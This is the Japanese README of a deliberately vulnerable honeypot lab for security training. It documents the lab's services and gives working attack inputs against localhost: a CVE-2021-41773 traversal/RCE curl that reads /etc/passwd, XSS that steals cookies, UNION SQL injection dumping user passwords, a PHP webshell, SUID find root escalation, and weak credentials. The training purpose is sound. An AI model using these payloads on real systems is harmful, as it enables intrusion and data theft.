# CyberGyudon Honeypot

セキュリティ学習を目的とした意図的に脆弱なハニーポット環境です。
Docker Compose で構築され、各種サービスの脆弱性と攻撃ログの監視・可視化機能を備えています。

> **WARNING**: この環境は意図的に脆弱性を含んでいます。
> 本番環境やインターネットに直接公開されたネットワークでは**絶対に使用しないでください**。
> 必ず隔離されたネットワーク（ローカル環境・プライベートネットワーク）で使用してください。

---

## アーキテクチャ

| サービス | ポート | 説明 |
|---|---|---|
| Apache 2.4.49 + PHP | 80, 443, 8080 | 脆弱な Web サーバー (CVE-2021-41773) |
| MySQL 5.7 | 3306 | データベース (弱い認証情報) |
| vsftpd | 21 | FTP サーバー (anonymous アクセス可) |
| OpenSSH | 22 | SSH サーバー (弱いパスワード) |
| Postfix | 25 | SMTP サーバー (オープンリレー) |
| Kibana | 5601 | ログ監視ダッシュボード |

## セットアップ手順

### 前提条件

- Docker 20.10+
- Docker Compose v2.0+
- 空きメモリ 4GB 以上（Elasticsearch 用）

### 起動

```bash
# リポジトリのディレクトリに移動
cd Honeypot

# 全サービスをビルド・起動
docker compose up -d --build

# ログを確認
docker compose logs -f
```

### 停止

```bash
# 全サービスを停止
docker compose down

# データも含めて完全削除
docker compose down -v --rmi all
```

### アクセス先

| URL | 説明 |
|---|---|
| http://localhost | Web アプリケーション (トップページ) |
| http://localhost/board/ | 掲示板 (Stored XSS) |
| http://localhost/search/ | 商品検索 (SQL Injection) |
| http://localhost/upload/ | ファイルアップロード (WebShell) |
| https://localhost | HTTPS アクセス (自己署名証明書) |
| http://localhost:8080 | 代替 HTTP ポート |
| http://localhost:5601 | Kibana ダッシュボード |

---

## 含まれる脆弱性の解説

### 1. CVE-2021-41773 - Apache パストラバーサル / RCE

Apache 2.4.49 に存在するパストラバーサル脆弱性です。URL のパス正規化の不備により、`..` を使ってドキュメントルート外のファイルにアクセスできます。`mod_cgi` が有効な場合、リモートコード実行 (RCE) も可能です。

**検証例:**

```bash
# パストラバーサル
curl 'http://localhost/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd'

# RCE (mod_cgi 経由)
curl -d 'echo; id' 'http://localhost/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh'
```

### 2. Stored XSS (掲示板)

掲示板の投稿内容がサニタイズされずにそのまま HTML として出力されます。
`htmlspecialchars()` が使用されていないため、`<script>` タグなどを含む投稿が他のユーザーのブラウザで実行されます。

**検証例:**

掲示板の名前またはメッセージ欄に以下を入力:

```
<script>alert('XSS')</script>
```

```
<img src=x onerror="alert(document.cookie)">
```

### 3. SQL Injection (検索)

検索クエリがプリペアドステートメントを使わず直接 SQL に連結されています。
`UNION` ベースの SQL インジェクションにより、他テーブルのデータを抽出可能です。

**検証例:**

```
# カラム数の特定
http://localhost/search/?q=' UNION SELECT 1,2,3,4,5-- -

# ユーザーテーブルの抽出
http://localhost/search/?q=' UNION SELECT id,username,password,email,role FROM users-- -

# 隠しフラグの発見
http://localhost/search/?q=' UNION SELECT id,flag_name,flag_value,hint,1 FROM secret_flags-- -
```

### 4. WebShell アップロード

ファイルアップロード機能に拡張子チェック・MIME タイプ検証がありません。
PHP ファイルをアップロードすることで、サーバー上で任意のコマンドを実行できます。
また、コンテナ起動時に `upload/uploads` の権限が緩く設定されるため、ボリュームマウント時でも WebShell の書き込みが成立する構成です。

**検証例:**

以下の内容で `shell.php` を作成してアップロード:

```php
<?php system($_GET['cmd']); ?>
```

アップロード後:

```bash
curl 'http://localhost/upload/uploads/shell.php?cmd=id'
curl 'http://localhost/upload/uploads/shell.php?cmd=cat%20/etc/passwd'
```

### 5. ローカル権限昇格 (SUID find)

`/usr/bin/find` に SUID ビットが付与されているため、低権限シェルから root へ権限昇格できます。
これは CRON 設定不備を使わない、ローカル権限昇格の学習用パスです。

```bash
# SUID バイナリ列挙
find / -perm -4000 -type f 2>/dev/null

# root 権限シェル取得
find . -exec /bin/sh -p \; -quit
id
```

### 6. FTP Anonymous アクセス

anonymous ログインが有効で、パスワードなしでファイルの閲覧・アップロードが可能です。

```bash
ftp localhost
# ユーザー名: anonymous / パスワード: (空)
```

### 7. SSH 弱パスワード

以下の弱い認証情報でログイン可能です:

| ユーザー | パスワード |
|---|---|
| admin | admin |
| root | toor |

### 8. SMTP オープンリレー

認証なしで任意の宛先にメール送信可能なオープンリレー設定です。

```bash
telnet localhost 25
EHLO test
MAIL FROM:<attacker@evil.com>
RCPT TO:<victim@example.com>
DATA
Subject: Test
This is a test email.
.
QUIT
```

### 9. MySQL 外部公開

MySQL が外部ポート (3306) で公開され、弱いパスワードが設定されています。

```bash
mysql -h 127.0.0.1 -u root -ppassword123 honeypot
```

---

## ログ監視 (ELK Stack)

### Kibana ダッシュボード

`http://localhost:5601` でアクセスできます。

Logstash のフィルタにより、以下の攻撃パターンが自動でタグ付けされます:

| タグ | 検知内容 |
|---|---|
| `attack_path_traversal` | パストラバーサル試行 |
| `attack_sqli` | SQL インジェクション試行 |
| `attack_xss` | XSS 試行 |
| `attack_webshell` | WebShell アップロード試行 |
| `attack_ssh_bruteforce` | SSH ブルートフォース試行 |
| `ssh_login_success` | SSH ログイン成功 |
| `ftp_activity` | FTP アクティビティ |
| `attack_sqli_direct` | MySQL 直接 SQLi 試行 |

### ログの確認

```bash
# 全サービスのログをリアルタイム表示
docker compose logs -f

# 特定サービスのログ
docker compose logs -f web
docker compose logs -f db
```

---

## 免責事項

本ソフトウェアは**セキュリティ教育・研究目的**でのみ使用してください。

- 本環境を許可なく第三者のネットワークに対して使用することは**違法**です
- 本環境をインターネットに公開することは**推奨しません**
- 本環境の使用によって発生したいかなる損害についても、作者は**一切の責任を負いません**
- 使用者は、自国の法律およびコンピュータ犯罪に関する法規を遵守する責任があります

本環境で学んだ技術は、**防御側の視点**で活用してください。
